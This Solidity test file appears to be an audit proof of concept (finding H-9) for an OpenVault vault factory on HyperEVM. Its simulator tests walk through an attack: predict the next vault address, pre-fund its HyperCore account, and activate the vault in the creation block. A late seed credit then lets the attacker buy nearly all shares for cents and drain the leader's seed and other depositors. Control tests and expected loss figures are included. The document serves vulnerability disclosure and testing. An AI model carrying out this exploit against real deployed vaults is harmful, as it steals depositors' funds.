// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {CoreSimulatorLib} from "@hyper-evm-lib/test/simulation/CoreSimulatorLib.sol";

import {OpenVault} from "../../src/OpenVault.sol";
import {IOpenVault} from "../../src/interfaces/IOpenVault.sol";
import {TradingMode, VaultParams} from "../../src/types/VaultTypes.sol";
import {VaultTestBase} from "../utils/VaultTestBase.sol";

/// @title H-9: predictable vault address, pre-created HyperCore account, activation in the creation block
/// @notice The factory creates vaults with CREATE, so the next vault's address is known in advance. Anyone can make
///         that address's HyperCore account exist beforehand (1 USDC account fee plus a cent). `activate()` then
///         passes in the creation block, where the seed still counts as in flight. From the next block the seed's
///         in-flight window is switched off; if the seed's HyperCore credit is late for that one block, the NAV is
///         the attacker's cent and a deposit buys almost every share for nothing. The attacker leaves once the
///         credits land.
///
///         Where (commit 066aded):
///         - contracts/src/VaultFactory.sol:156 `Clones.clone` (CREATE: address from the factory's nonce).
///         - contracts/src/OpenVault.sol:105-109: after the creation block the seed has no in-flight window
///           (`pendingCoreBase = type(int128).min`), relying on activation to wait for the seed.
///         - contracts/src/OpenVaultOps.sol:32-36 `activate`: checks only `coreUserExists`.
///         - contracts/src/OpenVaultBase.sol:288-299 `_activate`; :363-365 (USDC sent in this block always counts as
///           in flight); :274-275 (comment: the account exists only from the block after creation, which a
///           pre-created account breaks).
///
///         HyperCore behaviour assumed:
///         - a transfer to a new address creates its HyperCore account, visible to the precompiles from the next
///           EVM block;
///         - the CoreDepositWallet credit is a CoreWriter action that lands with a delay of up to a few seconds,
///           so it can be missing from the precompile reads of the next block. As in the project's own test
///           (contracts/test/attack/OutsiderAttacks.t.sol:84-85), a late credit is a block that ends without
///           `MockCoreDepositWallet.flush()`. How often this happens on mainnet was not measured.
///
///         Steps:
///         1. The attacker predicts the next vault address and pre-creates its HyperCore account with a cent left.
///         2. A leader creates a vault with a 1,000 USDC seed; in the same block the attacker calls `activate()`.
///         3. Next block, the seed's credit is late: the NAV is 0.01 USDC.
///         4. The attacker deposits, holds over 99.99% of the shares, and withdraws after the credits land.
///
///         Expected numbers (seed 1,000):
///         - site form defaults: the attacker pays 100 and takes out about 899.92; the seed is left worth about
///           160.09;
///         - leader minimum share 5%, no performance fee: about 947.37 gained for 0.18 USDC;
///         - Agent mode with a 1-day lock-up, a 20% drawdown stop and a 5% minimum share: the stop's distribution
///           pays the attacker about 947.55 for 0.18 USDC;
///         - a 500 USDC deposit made in the creation block is left worth about 0.05.
///         Controls: without the pre-created account, or with activation one block late, or with the seed credited
///         on time, the attacker gains nothing.
contract H9PredictableVaultAddressTest is VaultTestBase {
    address internal attacker = makeAddr("attacker");
    uint256 internal constant DUST = 0.01e6;

    function _formDefaults() internal pure returns (VaultParams memory p) {
        // The site's create-form defaults (contracts/test/FormDefaults.t.sol): no leader floor, no lock-up, stop off.
        p = _params(TradingMode.Strict);
        p.performanceFeeBps = 2000;
        p.closeFeeBps = 0;
        p.closeSlippageBps = 100;
        p.minLeaderShareBps = 0;
        p.maxDrawdownBps = 10_000;
    }

    /// @dev The attacker sends 1.01 USDC to the next vault address on HyperCore: 1 USDC is the account fee, a cent
    ///      stays.
    function _prefundNext() internal returns (address predicted) {
        predicted = vm.computeCreateAddress(address(factory), vm.getNonce(address(factory)));
        CoreSimulatorLib.forceAccountActivation(predicted);
        CoreSimulatorLib.forceSpotBalance(predicted, 0, uint64(DUST * 100));
    }

    function _create(VaultParams memory p) internal returns (OpenVault vault) {
        vm.prank(leader);
        vault = OpenVault(payable(factory.createVault{value: CREATION_FEE}(p, SEED)));
    }

    function _fund(OpenVault vault, address who, uint256 amount) internal {
        deal(address(usdc), who, amount);
        vm.prank(who);
        usdc.approve(address(vault), type(uint256).max);
    }

    /// @dev The attacker withdraws `shares` after the credits have landed.
    function _exit(OpenVault vault, uint256 shares) internal {
        _nextBlocks(vault.CORE_CREDIT_BLOCKS());
        vm.prank(attacker);
        uint256 id = vault.withdraw(shares, 0, new uint32[](0));
        _nextBlocks(2);
        vault.processWithdrawal(id, new uint32[](0));
    }

    /// @notice Main scenario with the site's form defaults.
    function test_prefundedAddressActivatedInCreationBlockTakesSeed() public {
        address predicted = _prefundNext();
        OpenVault vault = _create(_formDefaults());
        assertEq(address(vault), predicted, "the address was known in advance");

        // Same block: anyone activates (in the normal flow this reverts until the next block).
        vm.prank(attacker);
        vault.activate();
        assertTrue(vault.activated());
        assertApproxEqAbs(vault.sharePrice() / 1e12, 1e6, 20, "priced at 1 with the seed in flight");

        // Next block; the seed's credit is late. The NAV is the attacker's cent.
        CoreSimulatorLib.nextBlock();
        assertEq(vault.netAssets(), int256(DUST), "the seed is counted nowhere");
        emit log_named_decimal_uint("share price while the seed is late (USDC)", vault.sharePrice(), 18);

        _fund(vault, attacker, 100e6);
        vm.prank(attacker);
        uint256 shares = vault.deposit(100e6, type(uint256).max);
        assertGt(shares, 9999 * vault.balanceOf(leader), "the attacker holds over 99.99% of the shares");

        _exit(vault, shares);
        uint256 got = usdc.balanceOf(attacker);
        uint256 leaderLeft = vault.balanceOf(leader) * vault.sharePrice() / vault.PRICE_SCALE();
        emit log_named_decimal_uint("attacker paid in (USDC)", 100e6, 6);
        emit log_named_decimal_uint("attacker took out (USDC)", got, 6);
        emit log_named_decimal_uint("leader's 1,000 seed now worth (USDC)", leaderLeft, 6);
        // Only the leader's 20% performance fee on the attacker's gain comes back to the leader.
        assertGt(got, 100e6 + 750e6, "the attacker gained over 75% of the seed");
        assertLt(leaderLeft, 250e6, "the leader kept under a quarter of the seed");
    }

    /// @notice A leader's minimum share only caps the attacker at 95% of the shares, bought for 0.18 USDC.
    function test_leaderMinShareOnlyCapsLoss() public {
        VaultParams memory p = _formDefaults();
        p.minLeaderShareBps = 500;
        p.performanceFeeBps = 0;
        _prefundNext();
        OpenVault vault = _create(p);
        vm.prank(attacker);
        vault.activate();
        CoreSimulatorLib.nextBlock();

        _fund(vault, attacker, 100e6);
        vm.prank(attacker);
        uint256 shares = vault.deposit(0.18e6, type(uint256).max);
        _exit(vault, shares);

        uint256 gain = usdc.balanceOf(attacker) - 100e6;
        emit log_named_decimal_uint("attacker's gain for 0.18 USDC (USDC)", gain, 6);
        assertGt(gain, 900e6, "over 90% of the seed");
    }

    /// @notice Agent mode with every depositor protection a leader can switch on (1-day lock-up, 20% drawdown stop,
    ///         5% minimum share). The lock-up delays the attacker's withdrawal, but the leader's only lever, the
    ///         stop, pays everyone pro rata at once.
    function test_lockupStopAndMinShareDoNotProtectSeed() public {
        VaultParams memory p = _params(TradingMode.Agent);
        p.performanceFeeBps = 0;
        p.lockupSeconds = 1 days;
        p.maxDrawdownBps = 2000;
        p.minLeaderShareBps = 500;

        _prefundNext();
        OpenVault vault = _create(p);
        vm.prank(attacker);
        vault.activate();
        assertTrue(vault.activated());

        CoreSimulatorLib.nextBlock();
        assertEq(vault.netAssets(), int256(DUST));

        _fund(vault, attacker, 1e6);
        vm.prank(attacker);
        uint256 shares = vault.deposit(0.18e6, type(uint256).max);
        assertGt(shares * 100, vault.totalSupply() * 94, "attacker holds about 95% of the shares");
        vm.prank(attacker);
        vm.expectRevert(abi.encodeWithSelector(IOpenVault.LeaderShareTooLow.selector, uint256(500)));
        vault.deposit(0.05e6, type(uint256).max);

        // Credits land; the lock-up blocks a withdrawal for a day.
        _nextBlocks(vault.CORE_CREDIT_BLOCKS());
        vm.prank(attacker);
        vm.expectRevert();
        vault.withdraw(shares, 0, new uint32[](0));

        // The leader stops the vault: the distribution ignores the lock-up and pays pro rata.
        _stop(vault);
        uint256 before = usdc.balanceOf(attacker);
        _distributeAll(vault, 25);
        uint256 got = usdc.balanceOf(attacker) - before;
        emit log_named_decimal_uint("attacker paid in (USDC)", 0.18e6, 6);
        emit log_named_decimal_uint("attacker paid by the distribution (USDC)", got, 6);
        assertGt(got, SEED * 90 / 100, "the stop pays the attacker over 90% of the seed");
    }

    /// @notice A depositor in the creation block loses with the leader: her own deposit activates the vault there
    ///         (the account exists), and her USDC joins the seed's in-flight amount that is switched off after
    ///         that block.
    function test_creationBlockDepositorLosesWithLeader() public {
        VaultParams memory p = _params(TradingMode.Strict);
        p.performanceFeeBps = 0;
        p.maxDrawdownBps = 10_000;
        p.closeFeeBps = 0;
        _prefundNext();
        OpenVault vault = _create(p);

        _approveVault(vault, alice);
        vm.prank(alice);
        uint256 aliceShares = vault.deposit(500e6, type(uint256).max);
        assertTrue(vault.activated(), "Alice's deposit activated the vault in the creation block");
        assertApproxEqRel(aliceShares, 500e18, 0.001e18);

        CoreSimulatorLib.nextBlock();
        assertEq(vault.netAssets(), int256(DUST), "the seed and Alice's deposit are counted nowhere");
        _fund(vault, attacker, 100e6);
        vm.prank(attacker);
        uint256 shares = vault.deposit(100e6, type(uint256).max);
        _exit(vault, shares);

        uint256 aliceWorth = vault.balanceOf(alice) * vault.sharePrice() / vault.PRICE_SCALE();
        emit log_named_decimal_uint("attacker took out, paid in 100 (USDC)", usdc.balanceOf(attacker), 6);
        emit log_named_decimal_uint("Alice's 500 deposit now worth (USDC)", aliceWorth, 6);
        assertGt(usdc.balanceOf(attacker), 100e6 + (SEED + 500e6) * 99 / 100, "seed and Alice's deposit taken");
        assertLt(aliceWorth, 1e6, "Alice keeps under 1 USDC");
    }

    /// @notice Control: without the pre-created account nothing can activate in the creation block, and while the
    ///         seed's credit is late the next block cannot activate either.
    function test_noPrefundCreationBlockCannotActivate() public {
        OpenVault vault = _create(_formDefaults());
        vm.expectRevert(IOpenVault.CoreAccountMissing.selector);
        vault.activate();
        _approveVault(vault, alice);
        vm.prank(alice);
        vm.expectRevert(IOpenVault.NotActivated.selector);
        vault.deposit(500e6, type(uint256).max);

        CoreSimulatorLib.nextBlock();
        _fund(vault, attacker, 100e6);
        vm.prank(attacker);
        vm.expectRevert(IOpenVault.NotActivated.selector);
        vault.deposit(100e6, type(uint256).max);
    }

    /// @notice Control: with the account pre-created but activation one block late, activation waits for the seed
    ///         and the attacker's deposit is priced fairly.
    function test_activationOneBlockLateWaitsForSeed() public {
        _prefundNext();
        OpenVault vault = _create(_formDefaults());

        CoreSimulatorLib.nextBlock();
        vm.prank(attacker);
        vm.expectRevert(IOpenVault.NotActivated.selector);
        vault.activate();
        _fund(vault, attacker, 100e6);
        vm.prank(attacker);
        vm.expectRevert(IOpenVault.NotActivated.selector);
        vault.deposit(100e6, type(uint256).max);

        _nextBlocks(1);
        vm.prank(attacker);
        uint256 shares = vault.deposit(100e6, type(uint256).max);
        assertApproxEqRel(shares, 100e18, 0.001e18, "priced at 1");
    }

    /// @notice Control: activated in the creation block but with the seed credited on time, the attacker buys at
    ///         the fair price and gains nothing.
    function test_seedCreditedOnTimeGivesNoGain() public {
        _prefundNext();
        OpenVault vault = _create(_formDefaults());
        vm.prank(attacker);
        vault.activate();

        _nextBlocks(1);
        assertApproxEqRel(vault.sharePrice(), 1e18, 0.001e18);
        _fund(vault, attacker, 100e6);
        vm.prank(attacker);
        uint256 shares = vault.deposit(100e6, type(uint256).max);
        _exit(vault, shares);
        assertLe(usdc.balanceOf(attacker), 100e6, "no gain");
    }
}
